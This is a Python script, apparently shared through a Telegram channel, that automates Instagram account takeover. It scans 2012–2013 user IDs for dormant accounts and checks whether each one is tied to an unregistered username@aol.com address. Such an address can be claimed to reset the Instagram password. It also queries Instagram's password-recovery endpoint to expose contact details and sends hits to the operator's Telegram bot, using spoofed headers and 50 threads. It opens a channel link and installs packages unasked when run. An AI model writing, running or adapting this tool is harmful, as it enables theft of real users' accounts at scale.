#guts @p7s7s
import os
import sys
import re
import time
import random
import string
import json
import uuid
import base64
import hashlib
import threading
import requests
from rich.align import Align
from bs4 import BeautifulSoup
from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich import box
from rich.live import Live
from rich.text import Text
from user_agent import generate_user_agent
from hashlib import md5
from threading import Thread
from concurrent.futures import ThreadPoolExecutor
import httpx
import subprocess
import base64
import uuid
import random
import time
import json
import string
import hashlib

try:
    import h2
except ImportError:
    subprocess.check_call([sys.executable, "-m", "pip", "install", "h2"])
    import h2

try:
    import httpx
except:
    subprocess.check_call([sys.executable, "-m", "pip", "install", "httpx", "httpx[http2]"])
    import httpx  
import httpx, uuid, time, random, string, uuid, user_agent
try:
    from cfonts import render, say
except:
    os.system("pip install cfonts")

session_web = requests.Session()
session = requests.Session()

import threading


in_memory_tl_data = None

tl_lock = threading.Lock()
import webbrowser
channel_link = "https://t.me/ali313eme"
webbrowser.open(channel_link)

class ConfigManager:

    
    O = '\x1b[38;5;208m'
    R = '\033[1;31m'
    X = '\033[1;33m'
    F = '\033[2;32m'
    C = "\033[1;97m"
    B = '\033[2;36m'
    K = '\033[2;35m'
    C1 = '\033[2;35m'
    Rn = "\033[0m"
    BLUE = '\033[94m'
    RESET = '\033[0m'
    BOLD = '\033[1m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    GREEN = '\033[92m'
    CYAN = '\033[96m'
    MAGENTA = '\033[95m'
    
    def __init__(self):
        self.console = Console()
        self.selected_year = None
        self.filter_type = "1"
        self.uid_min = None
        self.uid_max = None
        self._show_banner()
        self._get_token()
        self._select_year()
        self._setup_uid_range()
    
    def _show_banner(self):
        self.console.clear()
        
        logo = f"""
\033[1;35m●─────━PS ──━●
\033[1;35m╱╱╭━━━┳━┳━━━┳━╮
\033[1;34m╭━┫╭━╮┃━┫╭━╮┃━┫
\033[1;35m┃╋┣╯╭╯┣━┣╯╭╯┣━┃
\033[1;34m┃╭╯╱┃╭┻━╯╱┃╭┻━╯
\033[1;35m╰╯╱╱┃┃╱╱╱╱┃┃

\033[1;34m  ×─> \033[1;35m━━━━━━━\033[1;34m━━━━━━━━━━\033[1;35m━━━━━━━━━━━━\033[1;35m━━━━━\033[1;34m━━━━━━\033[1;35m━━━━━ <─×\033[0m"""
        print(logo)
        print(f"""\033[1;35m  ×─> \033[1;34m━━━━━\033[1;35m━━━━━━━━\033[1;34m━━━━━━\033[1;35m━━━━━━━━━━━\033[1;35m━━━━━━━━\033[1;34m━━━━━━━ <─×
\033[1;35m  DEVELOPER \033[1;34m PS \033[1;35m-\033[1;34m
\033[1;35m  STATUS    \033[1;34m Premium
\033[1;35m  VERSION   \033[1;34m V/2.0
\033[1;35m  CHANNEL   \033[1;34m @ali313eme
\033[1;35m  DEV       \033[1;34m @p7s7s\033[0m""")
    
    def _get_token(self):
        print("\n")
        self.TOKEN = input(f"{self.MAGENTA}Enter Your Token : {self.RESET}")
        print("\n")
        self.CHAT_ID = input(f"{self.MAGENTA}Enter Your id : {self.RESET}")  
    
    def _select_year(self):
        self.console.print()
        self.console.print("[bold magenta]Select Account Creation Year[/bold magenta]")
        self.console.print("[dim]" + "─" * 40 + "[/dim]")
        self.console.print()
        self.console.print("  [magenta][1][/magenta] [white]2012[/white]")
        self.console.print("  [magenta][2][/magenta] [white]2013[/white]")
        self.console.print()
        self.console.print("[dim]" + "─" * 40 + "[/dim]")
        
        ch = self.console.input("[bold magenta]> [/bold magenta]")
        while ch not in ["1", "2"]:
            self.console.print("[red]Invalid choice[/red]")
            ch = self.console.input("[bold magenta]> [/bold magenta]")
        
        self.selected_year = ch
        self.console.clear()
    
    def _setup_uid_range(self):
        UID_RANGES = {
            "1": (222000000, 259000000),
            "2": (399848629, 463393667),
        }
        self.uid_min, self.uid_max = UID_RANGES[self.selected_year]


class AOLChecker:
    def __init__(self):
        pass

    def check_availability(self, email):
        try:
            if '@' in email:
                ex = email.split('@')[0]
            else:
                ex = email
            first_names = ["Liam", "Olivia", "Noah", "Emma", "Ava", "Sophia", "James", "Isabella", "Gabriella", "Mia"]
            last_names = ["Johnson", "Brown", "Davis", "Miller", "Wilson", "Taylor", "Moore", "Collins", "Anderson", "Thomas"]
            first_name = random.choice(first_names)
            last_name = random.choice(last_names)
            chars = string.ascii_letters + string.digits + "!@#$%^&*()-_=+"
            password = ''.join(random.choice(chars) for _ in range(12))
            agent = generate_user_agent()
            
            req = requests.get(
                "https://login.aol.com/account/create",
                params={
                    'appid': "com.aol.mobile.aolapp",
                    'appsrc': "aolandroid",
                    'appsrcv': "7.79.1",
                    'intl': "us",
                    'lang': "ar-YE",
                    'src': "androidphnx",
                    'srcv': "9.3.0",
                    '.asdk_embedded': "1",
                    'specId': "yidregsimplified",
                    'theme': "dark",
                    'context': "reg"
                },
                headers={'User-Agent': agent},
            )
            soup = BeautifulSoup(req.text, "html.parser")
            crumb = soup.find("input", {"name": "crumb"}).get("value", "")
            acrumb = soup.find("input", {"name": "acrumb"}).get("value", "")
            sessionIndex = soup.find("input", {"name": "sessionIndex"}).get("value", "")
            asId = soup.find("input", {"name": "asId"}).get("value", "")
            cook = req.cookies.get_dict()
            payload = {
                'browser-fp-data': "",
                'specId': "yidregsimplified",
                'context': "REGISTRATION",
                'cacheStored': "",
                'crumb': crumb,
                'acrumb': acrumb,
                'sessionIndex': sessionIndex,
                'done': "https://api.login.aol.com/oauth2/authorize?.asdk_embedded=1&.scrumb=0&appid=com.aol.mobile.aolapp&appsrcv=7.79.1&client_id=ao1mdQlo64j1qyTO&code_challenge=7LQ8uWRrtwSKPc5P0KBZ5cH-2IFb8Ia3JH_l8Tm1xyI&code_challenge_method=S256&intl=xa&language=ar-YE&nonce=AnbfCx3Atv6SU6r66D4YSrMI9Wawo0v0&push=0&redirect_uri=https%3A%2F%2Fapi.login.aol.com%2Fao1mdQlo64j1qyTO%2Fcallback%2Fauth&response_type=code&scope=openMailGeneral+favorites+offline_access+web_session+mail-w+sdct-w+ycal-w+sdps-r+openid+device_sso&sdk-device-id=ODliNjY1NTI4MWIyNjA3NjhjNzU3YWY3YTg5ZWQyYzFiY2M2OTI4YzIx&src=androidphnx&srcv=9.3.0&state=vp6ahqweCg9nDsoSuIe85A&theme=dark&webview=1&xphxattr=e6c3070e-59ea-4b12-bc99-97a49ea74141",
                'googleIdToken': "",
                'authCode': "",
                'attrSetIndex': "0",
                'specData': "",
                'deviceCapability': "",
                'tos0': "oath_freereg|us|en-US",
                'multiDomain': "",
                'asId': asId,
                'fingerprintCaptured': "",
                'firstName': first_name,
                'lastName': last_name,
                'userid-domain': "yahoo",
                'userId': ex,
                'password': password,
                'mm': str(random.randint(1, 12)),
                'dd': str(random.randint(1, 28)),
                'yyyy': str(random.randint(1990, 2002)),
                'signup': ""
            }
            headers = {
                'User-Agent': agent,
                'Accept-Encoding': "gzip, deflate, br, zstd",
                'sec-ch-ua-platform': "\"Android\"",
                'x-requested-with': "XMLHttpRequest",
                'sec-ch-ua': "\"Chromium\";v=\"148\", \"Android WebView\";v=\"148\", \"Not/A)Brand\";v=\"99\"",
                'sec-ch-ua-mobile': "?1",
                'origin': "https://login.aol.com",
                'sec-fetch-site': "same-origin",
                'sec-fetch-mode': "cors",
                'sec-fetch-dest': "empty",
                'referer': "https://login.aol.com/account/create",
                'accept-language': "ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7"
            }
            res = requests.post(
                "https://login.aol.com/account/module/create",
                params={
                    'appid': "com.aol.mobile.aolapp",
                    'appsrc': "aolandroid",
                    'appsrcv': "7.79.1",
                    'intl': "us",
                    'lang': "ar-YE",
                    'src': "androidphnx",
                    'srcv': "9.3.0",
                    '.asdk_embedded': "1",
                    'specId': "yidregsimplified",
                    'theme': "dark",
                    'done': "https://api.login.aol.com/oauth2/authorize?.asdk_embedded=1&.scrumb=0&appid=com.aol.mobile.aolapp&appsrcv=7.79.1&client_id=ao1mdQlo64j1qyTO&code_challenge=7LQ8uWRrtwSKPc5P0KBZ5cH-2IFb8Ia3JH_l8Tm1xyI&code_challenge_method=S256&intl=xa&language=ar-YE&nonce=AnbfCx3Atv6SU6r66D4YSrMI9Wawo0v0&push=0&redirect_uri=https%3A%2F%2Fapi.login.aol.com%2Fao1mdQlo64j1qyTO%2Fcallback%2Fauth&response_type=code&scope=openMailGeneral+favorites+offline_access+web_session+mail-w+sdct-w+ycal-w+sdps-r+openid+device_sso&sdk-device-id=ODliNjY1NTI4MWIyNjA3NjhjNzU3YWY3YTg5ZWQyYzFiY2M2OTI4YzIx&src=androidphnx&srcv=9.3.0&state=vp6ahqweCg9nDsoSuIe85A&theme=dark&webview=1&xphxattr=e6c3070e-59ea-4b12-bc99-97a49ea74141",
                    'validateField': "userId"
                },
                data=payload,
                headers=headers,
                cookies=cook,
            ).text
            if '{"errors":[]}' in res:
                return "good"
            elif 'userId' in res:
                return "bad"
            else:
                return "mad"
        except Exception as e:
            print(f"AOL Check Error: {e}")
            return "mad"


class InstagramChecker:
    
    def __init__(self, aol_checker: AOLChecker, config: ConfigManager):
        self.aol = aol_checker  
        self.config = config
    
    def _generate_android_ua(self):
        devices = [
            {"brand": "samsung", "model": "SM-G973F", "device": "beyond1", "board": "exynos9820", "cpu": "exynos9820"},
            {"brand": "samsung", "model": "SM-A536B", "device": "a53x", "board": "s5e8825", "cpu": "exynos1280"},
            {"brand": "samsung", "model": "SM-S918B", "device": "dm1q", "board": "kalama", "cpu": "qcom"},
            {"brand": "Google", "model": "Pixel 6", "device": "raven", "board": "raven", "cpu": "gs101"},
            {"brand": "Google", "model": "Pixel 7", "device": "panther", "board": "panther", "cpu": "gs201"},
            {"brand": "Xiaomi", "model": "M2102J20SG", "device": "ares", "board": "mt6893", "cpu": "mtk"},
            {"brand": "Xiaomi", "model": "Redmi Note 10", "device": "sweet", "board": "sm6150", "cpu": "qcom"},
            {"brand": "OnePlus", "model": "ONEPLUS A6003", "device": "OnePlus6", "board": "sdm845", "cpu": "qcom"},
            {"brand": "OPPO", "model": "CPH2371", "device": "OP4F1F", "board": "mt6893", "cpu": "mtk"},
            {"brand": "HUAWEI", "model": "ELE-L29", "device": "HWELE", "board": "kirin980", "cpu": "hisilicon"},
        ]
        
        device = random.choice(devices)
        android_version = random.choice(["10", "11", "12", "13", "14"])
        api_level = {"10": "29", "11": "30", "12": "31", "13": "33", "14": "34"}[android_version]
        dpi = random.choice(["320", "360", "394", "411", "420", "440", "450", "480"])
        width = random.choice(["720", "1080", "1440"])
        height = random.choice(["1520", "1600", "2280", "2340", "2400", "2560", "3200"])
        instagram_ver = f"{random.randint(280, 340)}.0.0.{random.randint(10, 40)}.{random.randint(80, 150)}"
        locale = random.choice(["en_US", "en_GB", "ar_SA"])
        random_num = random.randint(300000000, 400000000)
        
        return (f"Instagram {instagram_ver} Android ({api_level}/{android_version}; "
                f"{dpi}dpi; {width}x{height}; {device['brand']}; {device['model']}; "
                f"{device['device']}; {device['board']}; {locale}; {random_num})")
    
    def get_rest_info(self, username):
        headers = {
            'accept': '*/*',
            'accept-encoding': 'gzip, deflate, br, zstd',
            'accept-language': 'en-US,en;q=0.9,ar;q=0.8',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://www.instagram.com',
            'priority': 'u=1, i',
            'referer': 'https://www.instagram.com/accounts/password/reset/?source=fxcal',
            'sec-ch-prefers-color-scheme': 'dark',
            'sec-ch-ua': '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
            'sec-ch-ua-full-version-list': '"Chromium";v="148.0.7778.168", "Google Chrome";v="148.0.7778.168", "Not/A)Brand";v="99.0.0.0"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-model': '""',
            'sec-ch-ua-platform': '"Windows"',
            'sec-ch-ua-platform-version': '"19.0.0"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': 'Mozilla/5.0 (iPad; CPU OS 17_5_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1',
            'x-asbd-id': '359341',
            'x-csrftoken': 'H1CoCux1VkR2aRz7WQsv8lGE95UVqIbM',
            'x-ig-app-id': '936619743392459',
            'x-ig-max-touch-points': '0',
            'x-ig-www-claim': 'hmac.AR3AqgCGaNYKiaGD2p6t-h92EOVCVTLghiUNPQi3RzQ-KVuI',
            'x-instagram-ajax': '1039957696',
            'x-requested-with': 'XMLHttpRequest',
        }
        
        with httpx.Client(http2=True, timeout=20) as client:
            r = client.post(
                "https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/",
                headers=headers,
                data={
                    "email_or_username": username,
                    'flow': 'fxcal',
                    'jazoest': '22680',
                }
            ).text
        
        try:
            data = json.loads(r)
            if "message" in data:
                email_match = re.search(r'check\s+([^\s]+?)\s+for a link', data["message"])
                if email_match:
                    return email_match.group(1)
                else:
                    return "No Rest"      
            elif "contact_point" in data:
                return data["contact_point"]
            else:
                return "No Rest"      
        except:
            return "No Rest"
    
    def fetch_profile(self, username, domain):
        email = f"{username}@{domain}"
        url = f"https://www.instagram.com/{username}/"
        
        headers = {
    "Host": "www.instagram.com",
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:149.0) Gecko/20100101 Firefox/149.0",
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br",
    "X-Csrftoken": "LMkm23uLJ7sYpPsMGUDEpE",
    "X-Ig-App-Id": "936619743392459",
    "X-Asbd-Id": "359341",
    "X-Ig-Www-Claim": "0",
    "X-Web-Device-Id": "21D3196C-4ECC-458F-9151-64F03863854C",
    "X-Web-Session-Id": "dfhega:7xa077:lfdfqr",
    "X-Requested-With": "XMLHttpRequest",
    "Referer": "https://www.instagram.com/ahmed/?__a=1",
    "Sec-Fetch-Dest": "empty",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Site": "same-origin",
    "Te": "trailers"
}
        cookies = {
    "csrftoken": "LMkm23uLJ7sYpPsMGUDEpE",
    "datr": "EJ_WaaeXJPe7ZSBP-5VnHLcT",
    "ig_did": "21D3196C-4ECC-458F-9151-64F03863854C"
}
        
        try:
            clean_username = username.split("@")[0]
            api_url = "https://www.instagram.com/api/v1/users/web_profile_info/"
            params = {"username": clean_username}

            
            with httpx.Client(http2=True,follow_redirects=True, timeout=30) as client:
                response = client.get(api_url, headers=headers, cookies=cookies, params=params)
                
                if response.status_code != 200:
                    return {
                        'username': username,
                        'email': email,
                        'url': url,
                        'rest': self.get_rest_info(username)
                    }
                
                data = response.json()['data']['user']
                
                name = data.get('full_name', '')
                followers = data.get('edge_followed_by', {}).get('count', 0)
                following = data.get('edge_follow', {}).get('count', 0)
                posts = data.get('edge_owner_to_timeline_media', {}).get('count', 0)
                
                return {
                    'name': name,
                    'username': clean_username,
                    'email': email,
                    'followers': followers,
                    'following': following,
                    'posts': posts,
                    'url': url,
                    
                    
                }
        except Exception as e:
            pass
        
        return {
            'username': username,
            'email': email,
            'url': url,
            
        }
#@p7s7s    
    def check_email(self, email):
        android_ua = self._generate_android_ua()
        
        url = "https://i.instagram.com/api/v1/users/check_email/"
        headers = {
            'User-Agent': android_ua,
            'content-type': "application/x-www-form-urlencoded; charset=UTF-8"
        }
        
        
        try:
            with httpx.Client(http2=True, timeout=30) as client:
                response = client.post(url, data=f"email={email}", headers=headers)
                
                
                if 'email_is_taken' in str(response.text):
                    return True
                return False
        except Exception as e:
            return False


class DisplayManager:

    
    def __init__(self, config: ConfigManager):
        self.config = config
        self.hits = 0
        self.bad_insta = 0
        self.bad_email = 0
        self.current_email = ""
        self.results = []
        self.lock = threading.Lock()
        self._start_display_thread()
    
    def _start_display_thread(self):
        def update_loop():
            while True:
                with self.lock:
                    sys.stdout.write(f"\r       {self.config.MAGENTA}Hits: {self.hits}{self.config.RESET} | {self.config.RED}Bad Insta: {self.bad_insta}{self.config.RESET} | {self.config.GREEN}Bad Email: {self.bad_email}{self.config.RESET} | {self.config.CYAN}By: @p7s7s{self.config.RESET}")
                    sys.stdout.flush()
                time.sleep(0.1)
        
        Thread(target=update_loop, daemon=True).start()
    
    def update_stats(self, hits=None, bad_insta=None, bad_email=None, current_email=None):
        with self.lock:
            if hits is not None:
                self.hits = hits
            if bad_insta is not None:
                self.bad_insta = bad_insta
            if bad_email is not None:
                self.bad_email = bad_email
            if current_email is not None:
                self.current_email = current_email
    
    def print_hit(self, msg):
        with self.lock:
            sys.stdout.write("\n")  
            sys.stdout.write("-" * 50 + "\n")
            sys.stdout.write(msg + "\n")
            sys.stdout.write("-" * 50 + "\n")
            sys.stdout.flush()

class ReportManager:

    
    def __init__(self, config: ConfigManager):
        self.config = config
    
    def send_telegram(self, msg):
        try:
            requests.get(
                f"https://api.telegram.org/bot{self.config.TOKEN}/sendMessage",
                params={"chat_id": self.config.CHAT_ID, "text": msg, "parse_mode": "HTML"},
                timeout=10
            )
        except:
            pass
    
    def save_to_file(self, msg, filename='hits1.txt'):
        with open(filename, 'a', encoding='utf-8') as f:
            f.write(f'{msg}\n')
    
    def format_result(self, data, year, filter_type):
        if 'name' in data:
            # رسالة نظيفة بدون أكواد ANSI للتليجرام
            msg = f'''
━━━━  Insta & Aol ━━━━

  Name : {data['name']}
  Username : @{data['username']}
  Email : {data['email']}
  Followers : {data['followers']}
  Following : {data['following']}
  Posts : {data['posts']}
🔗 instagram.com/{data['username']}

━━━━━━ @p7s7s | @ali313eme ━━━━━━
'''
            # نسخة ملونة للكونسول فقط
            self.colored_msg = f'''
\033[1;35m━━━━  Insta & Aol ━━━━\033[0m

\033[1;34m  Name :\033[0m {data['name']}
\033[1;35m  Username :\033[0m @{data['username']}
\033[1;34m  Email :\033[0m {data['email']}
\033[1;35m  Followers :\033[0m {data['followers']}
\033[1;34m  Following :\033[0m {data['following']}
\033[1;35m  Posts :\033[0m {data['posts']}
\033[1;34m🔗 instagram.com/{data['username']}\033[0m

\033[1;35m━━━━━━ @p7s7s | @ali313eme ━━━━━━\033[0m
'''
        else:
            # رسالة نظيفة بدون أكواد ANSI للتليجرام
            msg = f'''
━━━━   Insta & Aol ━━━━
  User : @{data['username']}
  Email : {data['email']}
🔗 instagram.com/{data['username']}

━━━━━━━━ Guts ━━━━━━━━
'''
            # نسخة ملونة للكونسول فقط
            self.colored_msg = f'''
\033[1;35m━━━━   Insta & Aol ━━━━\033[0m
\033[1;34m  User :\033[0m @{data['username']}
\033[1;35m  Email :\033[0m {data['email']}
\033[1;34m🔗 instagram.com/{data['username']}\033[0m

\033[1;35m━━━━━━━━ Guts ━━━━━━━━\033[0m
'''
        return msg
    
    def get_colored_msg(self):
        return getattr(self, 'colored_msg', '')



class UserCollector:

    
    def __init__(self, config: ConfigManager, insta_checker: InstagramChecker, 
                 display: DisplayManager, reporter: ReportManager):
        self.config = config
        self.insta = insta_checker
        self.display = display
        self.reporter = reporter
        
        self.found_usernames = set()
        self.processed_ids = set()
        self.lock = threading.Lock()
        self.hits = 0
        self.bad_insta = 0
        self.bad_email = 0
    
    def _get_year_display(self):
        year_map = {"1": 2012, "2": 2013}
        return year_map[self.config.selected_year]
    
    def _should_skip_user(self, user_data):
        username = user_data.get('username', '')
        
        if '_' in username:
            return True
        
        if len(username) < 9:
            return True
        
        is_private = user_data.get('is_private', True)
        follower_count = user_data.get('follower_count', 0)
        following_count = user_data.get('following_count', 0)
        
        if is_private or follower_count > 3 or following_count > 5:
            return True
        
        return False
    
    def _generate_user_agent(self):
        rnd = str(random.randint(150, 999))
        return ("Instagram 311.0.0.32.118 Android ("
                + random.choice(["23/6.0", "24/7.0", "25/7.1.1", "26/8.0", "27/8.1", "28/9.0"])
                + "; " + str(random.randint(100, 1300)) + "dpi; "
                + str(random.randint(200, 2000)) + "x" + str(random.randint(200, 2000)) + "; "
                + random.choice(["SAMSUNG", "HUAWEI", "LGE/lge", "HTC", "ASUS", "ZTE", "ONEPLUS", "XIAOMI", "OPPO", "VIVO", "SONY", "REALME", "INFINIX"])
                + "; SM-T" + rnd + "; SM-T" + rnd + "; qcom; en_US; 545986"
                + str(random.randint(111, 999)) + ")")
    
    def _get_random_id(self):
        while True:
            uid = str(random.randrange(self.config.uid_min, self.config.uid_max))
            with self.lock:
                if uid not in self.processed_ids:
                    self.processed_ids.add(uid)
                    return uid
    
    def _process_user(self):
        while True:
            try:
                uid = self._get_random_id()
                lsd = ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=32))
                
                headers = {
                'accept': '*/*',
        'content-type': 'application/x-www-form-urlencoded',
        'user-agent': 'Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15',
        'x-asbd-id': '359341',
          'x-csrftoken': 'njXfzdB0S2d5HR-tZJ6Zfm',
                    'X-FB-LSD': lsd,
                }
                
                data = {
                    "lsd": lsd,
                    "variables": json.dumps({"id": uid, "render_surface": "PROFILE"}),
                    "doc_id": "7663723823674585"
                }
                

                
                response = session_web.post('https://www.instagram.com/api/graphql', headers=headers, data=data)

                
                
                try:
                    resp_json = response.json()
                except:
                    continue
                
                user_data = resp_json.get('data', {}).get('user', {})
                if not user_data:
                    continue
                
                username = user_data.get('username', '')
                
                with self.lock:
                    if username in self.found_usernames:
                        continue
                
                if self._should_skip_user(user_data):
                    continue
                
                with self.lock:
                    self.found_usernames.add(username)
                
                email = f"{username}@aol.com"
                
                self.display.update_stats(current_email=email)
                
                if self.insta.check_email(email):
                    if self.insta.aol.check_availability(email) == 'good':
                        profile_data = self.insta.fetch_profile(username, "aol.com")
                        
                        with self.lock:
                            self.hits += 1
                            if self.hits % 10 == 0 and os.path.exists("tl.txt"):
                                os.remove("tl.txt")
                        
                        self.display.update_stats(hits=self.hits)
                                                                        
                        year = self._get_year_display()
                        msg = self.reporter.format_result(profile_data, year, self.config.filter_type)
                        colored_msg = self.reporter.get_colored_msg()
                        
                        # عرض ملون في الكونسول
                        self.display.print_hit(colored_msg)
                        
                        # إرسال نظيف إلى تيليجرام
                        self.reporter.send_telegram(msg)
                        
                        # حفظ نظيف في الملف
                        self.reporter.save_to_file(msg)
                    else:
                        with self.lock:
                            self.bad_email += 1
                        self.display.update_stats(bad_email=self.bad_email)
                        
                else:
                    with self.lock:
                        self.bad_insta += 1
                    self.display.update_stats(bad_insta=self.bad_insta)
                    
                
            except Exception:
                continue
    
    def start(self, thread_count=50):
        threads = []
        for _ in range(thread_count):
            t = Thread(target=self._process_user)
            t.daemon = True
            t.start()
            threads.append(t)
        
        return threads



def main():
    config = ConfigManager()
    aol_checker = AOLChecker()  
    insta_checker = InstagramChecker(aol_checker, config)  
    display = DisplayManager(config)
    reporter = ReportManager(config)
    collector = UserCollector(config, insta_checker, display, reporter)
    
    threads = collector.start(thread_count=50)
    
    try:
        while True:
            continue
    except KeyboardInterrupt:
        config.console.print("\n[red]تم إيقاف الأداة[/red]")


if __name__ == "__main__":
    main()

#@ftnsit
